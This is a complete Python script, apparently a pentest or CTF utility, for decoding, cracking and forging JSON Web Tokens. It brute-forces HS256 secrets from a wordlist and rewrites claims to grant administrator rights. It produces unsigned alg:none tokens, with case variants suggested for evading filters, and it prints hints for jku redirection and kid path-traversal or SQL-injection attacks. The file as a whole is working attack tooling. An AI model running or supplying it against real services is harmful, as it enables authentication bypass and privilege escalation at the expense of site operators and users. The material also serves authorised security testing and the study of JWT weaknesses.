#!/usr/bin/env python3
"""Decode, inspect, crack and forge JWTs. Standard library only - works offline.

  python jwt_tool.py <token>
  python jwt_tool.py <token> --wordlist wordlists/jwt_secrets.txt
  python jwt_tool.py <token> --set role=admin --secret s3cr3t
  python jwt_tool.py <token> --set isAdmin=true --none
"""
import argparse
import base64
import hashlib
import hmac
import json
import sys
import time
from pathlib import Path


def b64d(part):
    part = part.strip()
    part += "=" * (-len(part) % 4)
    return base64.urlsafe_b64decode(part)


def b64e(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def encode(obj):
    return b64e(json.dumps(obj, separators=(",", ":")).encode())


def decode(token):
    parts = token.strip().split(".")
    if len(parts) < 2:
        sys.exit("not a JWT (expected header.payload.signature)")
    header = json.loads(b64d(parts[0]))
    payload = json.loads(b64d(parts[1]))
    return header, payload, (parts[2] if len(parts) > 2 else "")


def sign_hs256(header, payload, secret, keep_alg=False):
    if not keep_alg:
        header = dict(header)
        header["alg"] = "HS256"
    data = f"{encode(header)}.{encode(payload)}".encode()
    sig = hmac.new(secret.encode(), data, hashlib.sha256).digest()
    return f"{data.decode()}.{b64e(sig)}"


def sign_none(header, payload):
    header = dict(header)
    header["alg"] = "none"
    return f"{encode(header)}.{encode(payload)}."


def crack(token, wordlist):
    parts = token.split(".")
    if len(parts) != 3:
        return None
    data = f"{parts[0]}.{parts[1]}".encode()
    want = b64d(parts[2])
    for word in Path(wordlist).read_text(encoding="utf-8", errors="replace").splitlines():
        word = word.rstrip("\r")
        if not word:
            continue
        got = hmac.new(word.encode(), data, hashlib.sha256).digest()
        if hmac.compare_digest(got, want):
            return word
    return None


def apply_sets(payload, items):
    for item in items or []:
        if "=" not in item:
            sys.exit(f"--set wants key=value, got {item!r}")
        key, value = item.split("=", 1)
        try:
            payload[key] = json.loads(value)
        except json.JSONDecodeError:
            payload[key] = value
    return payload


def show(header, payload):
    print("Header:", json.dumps(header, indent=2))
    print("Payload:", json.dumps(payload, indent=2))

    now = int(time.time())
    for claim, label in (("iat", "issued"), ("nbf", "not before"), ("exp", "expires")):
        value = payload.get(claim)
        if isinstance(value, (int, float)):
            delta = int(value - now)
            state = "in the FUTURE" if delta > 0 else "in the past"
            stamp = time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime(value))
            print(f"  {label:<10} {claim}={stamp} ({abs(delta) // 3600}h {state})")

    for claim in ("sub", "user", "username", "role", "admin", "isAdmin", "is_admin", "scope", "kid", "jku"):
        if claim in payload:
            print(f"  claim {claim} = {payload[claim]!r}")

    alg = str(header.get("alg", "")).lower()
    if alg == "none":
        print("  !! alg=none - server may accept unsigned tokens")
    if alg.startswith("hs") and "jku" in header:
        print("  !! jku present - point it at your own JWKS")
    if "kid" in header:
        print("  !! kid present - try path traversal / SQLi in kid")


def main():
    ap = argparse.ArgumentParser(description="Decode / crack / forge JWTs")
    ap.add_argument("token", help="the JWT, or @file.txt to read it from a file")
    ap.add_argument("--wordlist", help="HS256 secret wordlist")
    ap.add_argument("--set", action="append", metavar="KEY=VALUE", help="modify a claim (repeatable)")
    ap.add_argument("--secret", help="re-sign with this HS256 secret")
    ap.add_argument("--keep-alg", action="store_true",
                    help="keep the original header alg when re-signing (default: force HS256)")
    ap.add_argument("--none", action="store_true", help="emit an alg:none token")
    args = ap.parse_args()

    token = args.token
    if token.startswith("@"):
        token = Path(token[1:]).read_text(encoding="utf-8").strip()

    header, payload, _ = decode(token)
    show(header, payload)

    if args.wordlist:
        found = crack(token, args.wordlist)
        print("\nHS256 secret:", repr(found) if found else "not in wordlist")

    payload = apply_sets(payload, args.set)

    if args.none:
        print("\nalg:none token:\n" + sign_none(header, payload))
        print("Variants worth trying: none, None, NONE, nOnE; blank signature or keep the original.")

    if args.secret:
        print(f"\nHS256 re-signed (secret={args.secret!r}):\n" + sign_hs256(header, payload, args.secret, args.keep_alg))

    if args.set and not (args.secret or args.none):
        print("\nClaims changed but not signed. Add --secret or --none to get a token.")


if __name__ == "__main__":
    main()
